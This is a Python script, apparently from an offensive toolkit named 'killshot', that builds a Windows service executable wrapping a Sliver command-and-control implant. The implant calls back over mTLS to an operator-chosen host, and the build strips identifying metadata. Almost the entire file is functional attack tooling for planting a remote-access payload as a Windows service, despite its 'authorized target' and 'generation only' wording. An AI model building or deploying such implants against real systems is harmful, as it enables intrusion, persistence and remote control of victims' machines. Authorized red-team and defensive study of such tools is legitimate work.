#!/usr/bin/env python3
"""Build a standalone service-aware Windows EXE for an authorized target service."""

from __future__ import annotations

import argparse
import json
import os
from pathlib import Path
import re
import secrets
import subprocess
import sys
import tempfile

from killshot_ops import OpsError, SliverOrchestrator, TargetProfile


SERVICE_NAME = re.compile(r"^[A-Za-z0-9_.-]+$")


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="killshot service",
        description="Generate a service-aware EXE locally; nothing is uploaded or executed on a target.",
    )
    parser.add_argument("--service", required=True, help="exact Windows service name")
    parser.add_argument("--lhost", required=True, help="Sliver mTLS callback address")
    parser.add_argument("--lport", type=int, default=4444, help="Sliver mTLS listener port")
    parser.add_argument("--output", "-o", help="output EXE path")
    parser.add_argument("--generate", action="store_true", help="force a fresh Sliver payload")
    parser.add_argument("--server-binary", default="/usr/bin/sliver-server")
    parser.add_argument("--arch", choices=("amd64", "386"), default="amd64")
    return parser.parse_args(argv)


def generate(args: argparse.Namespace) -> tuple[Path, str]:
    if not SERVICE_NAME.fullmatch(args.service):
        raise OpsError("service name may contain only letters, digits, dots, underscores, and hyphens")
    if not 1 <= args.lport <= 65535:
        raise OpsError("lport must be between 1 and 65535")
    output = Path(
        args.output or Path.home() / "killshot" / f"{args.service}-service.exe"
    ).expanduser().resolve()
    profile = TargetProfile(
        name=f"killshot-service-{args.service}"[:64],
        host="standalone",
        username="service-generator",
        authorized=True,
        auth="prompt",
        callback=args.lhost,
        listener_port=args.lport,
        platform="windows",
        arch=args.arch,
        server_binary=args.server_binary,
    )
    ops = SliverOrchestrator(profile)
    payload, _digest, session_name, reused = ops.generate_or_reuse(force=args.generate)
    template = Path(__file__).with_name("runner_src") / "service_runner.go"
    source = template.read_text(encoding="utf-8")
    source = source.replace("__SERVICE_NAME__", json.dumps(args.service))
    source = source.replace("__PAYLOAD_ENCODED__", payload.read_text(encoding="ascii").strip())
    output.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    environment = os.environ.copy()
    environment.update({
        "GOOS": "windows",
        "GOARCH": args.arch,
        "CGO_ENABLED": "0",
    })
    with tempfile.TemporaryDirectory(prefix="killshot-service-") as tmp:
        generated = Path(tmp) / "service_runner.go"
        generated.write_text(source, encoding="utf-8")
        result = subprocess.run(
            [
                "go", "build", "-mod=mod", "-trimpath",
                "-ldflags", f"-s -w -buildid={secrets.token_hex(8)}",
                "-o", str(output), str(generated),
            ],
            cwd=Path(__file__).parent,
            env=environment,
            capture_output=True,
            text=True,
            timeout=300,
        )
    if result.returncode or not output.is_file():
        detail = (result.stdout + result.stderr).strip()
        raise OpsError(f"service EXE build failed: {detail}")
    output.chmod(0o600)
    print(f"[+] Sliver payload {'reused' if reused else 'generated'}: {payload}")
    print(f"[+] Expected session: {session_name}")
    print(f"[+] Service EXE: {output}")
    print("[+] Generation only; upload and execution were not performed")
    print(f"[*] Manual recovery if needed: {output.name} --restore")
    return output, session_name


def main(argv: list[str] | None = None) -> int:
    try:
        generate(parse_args(argv))
        return 0
    except (OpsError, OSError, subprocess.SubprocessError) as exc:
        print(f"[-] {exc}")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
